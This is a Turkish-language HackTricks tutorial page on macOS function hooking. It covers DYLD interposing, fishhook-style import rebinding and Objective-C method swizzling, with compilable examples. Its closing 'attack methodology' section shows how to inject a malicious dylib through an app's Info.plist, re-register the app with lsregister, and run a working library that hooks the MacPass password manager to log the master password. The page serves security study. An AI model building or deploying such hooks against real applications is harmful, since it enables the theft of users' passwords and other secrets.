# <span class="translation-source-anchor" id="macos-function-hooking"></span>macOS’te Fonksiyon Kancalama

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>Fonksiyon Araya Sokma

**Bir dylib** oluşturun ve içinde **`__interpose` (`__DATA___interpose`)** bölümü (veya **`S_INTERPOSING`** bayrağı taşıyan bir bölüm) bulundurun. Bu bölüm, şu işlevlere işaret eden **işlev işaretçisi** çiftlerini içerir: **orijinal** ve **yerine geçecek** işlevler.

Ardından, **`DYLD_INSERT_LIBRARIES`** ile dylib’i **enjekte edin** (araya sokma işleminin ana uygulama yüklenmeden önce gerçekleşmesi gerekir). Açıkçası [**`DYLD_INSERT_LIBRARIES`** kullanımına yönelik **kısıtlamalar** burada da geçerlidir](macos-library-injection/index.html#check-restrictions).

### <span class="translation-source-anchor" id="interpose-printf"></span>printf işlevini araya sokma

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> **`DYLD_PRINT_INTERPOSING`** ortam değişkeni, araya sokma işlemlerinde hata ayıklamak için kullanılabilir ve araya sokma sürecini yazdırır.

Ayrıca, **araya sokma işleminin süreç ile yüklenen kitaplıklar arasında gerçekleştiğini** ve paylaşılan kitaplık önbelleğinde çalışmadığını unutmayın.

### <span class="translation-source-anchor" id="dynamic-interposing"></span>Dinamik Araya Sokma

Artık **`dyld_dynamic_interpose`** işlevini kullanarak bir işlevi dinamik olarak araya sokmak da mümkün. Bu, bir işlevi yalnızca **başlangıçta** değil, **çalışma zamanında** da **programatik olarak** araya sokmanıza olanak tanır.

Yalnızca **çiftleri** , yani **değiştirilecek işlevi ve yerine geçecek** işlevi belirtmeniz yeterlidir.

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>İçe Aktarma Tablosunu Yeniden Bağlama (fishhook tarzı)

Süreç **içinde** zaten kod çalıştırabiliyorsanız ve hedefi yeniden başlatmadan **içe aktarılan bir C işlevine** kanca eklemek istiyorsanız, yaygın bir yöntem **sembol yeniden bağlama** dır (**`fishhook`** ile yaygınlaşmıştır).

Bu teknik, **`__interpose`** bölümünü kullanmak yerine Mach-O üst verilerini (`__LINKEDIT` -> dolaylı sembol tablosu -> `__la_symbol_ptr` / `__nl_symbol_ptr`) dolaşır ve geçerli görüntünün kullandığı **içe aktarma yuvasının üzerine yazar** . Bu yöntem, **zaten çalışmakta olan** bir süreçteki işlevlere veya **`rebind_symbols_image`** ile **tek bir görüntüye** kanca eklemek için çok kullanışlıdır.<sup>[[2]](#references)</sup>

> [!TIP]
> Bu yalnızca gerçekten bir **içe aktarma işaretçisi** üzerinden yapılan çağrıları etkiler. Hedef işlev **aynı görüntü içinden doğrudan çağrılıyorsa**, yeniden yazılacak bir içe aktarma yuvası yoktur; dolayısıyla bu teknik o çağrı noktasını görmez.

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

Son macOS sürümlerinde yeniden bağlama hedeflerinin çoğu artık yazılabilir **`__DATA`** sayfalarında bulunmuyor. İşaretçi yamalamadan önce yeniden bağlayıcıların genellikle **`__DATA_CONST`** bölümünü geçici olarak yazılabilir hâle getirmesi gerekir. Ayrıca Apple Silicon / **`arm64e`** üzerinde **`__AUTH_CONST.__auth_got`** içinde kimliği doğrulanmış işaretçiler ve ek dolaylı yönlendirme bulunmasını beklemelisiniz. Bu nedenle yalnızca klasik tembel/tembel olmayan sembol işaretçisi bölümlerini tarayan bir yeniden bağlayıcı bazı çağrı noktalarını kaçırabilir.<sup>[[3]](#references)</sup>

> [!CAUTION]
> **`arm64e`** ABI’si birçok işlev işaretçisi için **İşaretçi Kimlik Doğrulaması (PAC)** kullanır. Intel’de daha önce işe yarayan gelişigüzel işaretçi yazma işlemleri Apple Silicon’da bir çağrı noktasını bozabilir. Kendi yeniden bağlayıcınızı veya satır içi kanca aracınızı yazarken, **`<ptrauth.h>`** gibi **`ptrauth_sign_unauthenticated`** yardımcılarını kullanmaya hazır olun; **`ptrauth_auth_and_resign`** kullanın ve özellikle **`arm64e`** hedeflerinde test edin.

**`__AUTH`**, **`__AUTH_CONST`** ve **`__auth_got`** hakkında daha fazla ayrıntı için [bu sayfaya](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md) göz atın.

## <span class="translation-source-anchor" id="method-swizzling"></span>Yöntem Swizzling

Objective-C'de bir yöntem şu şekilde çağrılır: **`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

**nesne**, **yöntem** ve **parametreler** gerekir. Bir yöntem çağrıldığında, **bir ileti gönderilir** ; bunun için **`objc_msgSend`** işlevi kullanılır: `int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

Nesne **`someObject`**, yöntem **`@selector(method1p1:p2:)`** ve bağımsız değişkenler **value1**, **value2** şeklindedir.

Nesne yapılarını izleyerek, yöntem kodunun **bulunduğu** ve yöntem adlarının **adları** ile bu koda ait **işaretçilerin** yer aldığı bir **yöntem dizisine** ulaşmak mümkündür.<sup>[[1]](#references)</sup>

> [!CAUTION]
> Yöntemlere ve sınıflara adları üzerinden erişildiğinden, bu bilgilerin ikili dosyada saklandığını ve dolayısıyla `otool -ov </path/bin>` veya [`class-dump </path/bin>`](https://github.com/nygard/class-dump) ile alınabileceğini unutmayın.

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>Ham yöntemlere erişim

Aşağıdaki örnekte olduğu gibi, yöntemlerin adı, parametre sayısı veya adresi gibi bilgilerine erişmek mümkündür:

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>method_exchangeImplementations ile yöntem swizzling

**`method_exchangeImplementations`** işlevi, bir işlevin **uygulama** **adresini** **diğerinin uygulama adresiyle** **değiştirmenizi** sağlar.

> [!CAUTION]
> Böylece, bir işlev çağrıldığında **diğer işlev yürütülür**.

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> Bu durumda, **meşru yöntemin uygulama kodu** **yöntemin** **adını** denetlerse, bu swizzling'i **tespit** edip çalışmasını engelleyebilir. **tespit edebilir** ve çalışmasını engelleyebilir.
>
> Aşağıdaki teknikte bu kısıtlama yoktur.

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>method_setImplementation ile yöntem swizzling

Önceki yöntem tuhaftır; çünkü iki yöntemin uygulamalarını karşılıklı olarak değiştirirsiniz. **`method_setImplementation`** işlevini kullanarak bir yöntemin **uygulamasını** **diğer yöntem için** **değiştirebilirsiniz** .

Yeni uygulamadan özgün yöntemi çağıracaksanız, üzerine yazmadan önce **özgün uygulamanın adresini saklamayı** unutmayın; aksi takdirde bu adresi bulmak daha sonra çok daha zor olacaktır.

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>Hook Saldırısı Yöntemi

Bu sayfada işlevlere hook eklemenin farklı yolları ele alındı. Ancak bunlar, **saldırılacak süreç içinde kod çalıştırmayı** gerektiriyordu.

Bunu yapmanın en kolay tekniği, [ortam değişkenleri aracılığıyla Dyld enjekte etmek veya onu ele geçirmektir](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md). Ancak sanırım bu, [Dylib süreç enjeksiyonu](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port) aracılığıyla da yapılabilir.

Ancak her iki seçenek de **korumasız** ikili dosyalarla/süreçlerle **sınırlıdır** . Sınırlamalar hakkında daha fazla bilgi edinmek için her tekniği inceleyin.

Ancak işlev kancalama saldırısı oldukça özeldir; saldırgan bunu **bir süreç içindeki hassas bilgileri çalmak** için yapar (aksi durumda süreç enjeksiyonu saldırısı gerçekleştirirdi). Bu hassas bilgiler MacPass gibi kullanıcı tarafından indirilen uygulamalarda bulunabilir.

Bu nedenle saldırganın izleyebileceği yol, ya bir güvenlik açığı bulmak ya da uygulamanın imzasını kaldırıp uygulamanın Info.plist dosyası üzerinden **`DYLD_INSERT_LIBRARIES`** ortam değişkenini enjekte ederek şuna benzer bir şey eklemektir:

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

ardından uygulamayı **yeniden kaydedin** :

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

Bilgileri dışarı sızdırmak için kancalama kodunu bu kitaplığa ekleyin: parolalar, mesajlar...

> [!CAUTION]
> macOS'in daha yeni sürümlerinde, uygulama ikili dosyasının **imzasını kaldırırsanız** ve uygulama daha önce çalıştırılmışsa macOS'in uygulamayı artık **çalıştırmayacağını** unutmayın.

#### <span class="translation-source-anchor" id="library-example"></span>Kitaplık örneği

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Metot Swizzling'i - NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook: Mach-O ikili dosyalarındaki sembolleri dinamik olarak yeniden bağlama sürecini kolaylaştıran bir kitaplık](https://github.com/facebook/fishhook)
- [3] [İşaretçi Kimlik Doğrulaması — Clang Belgeleri](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


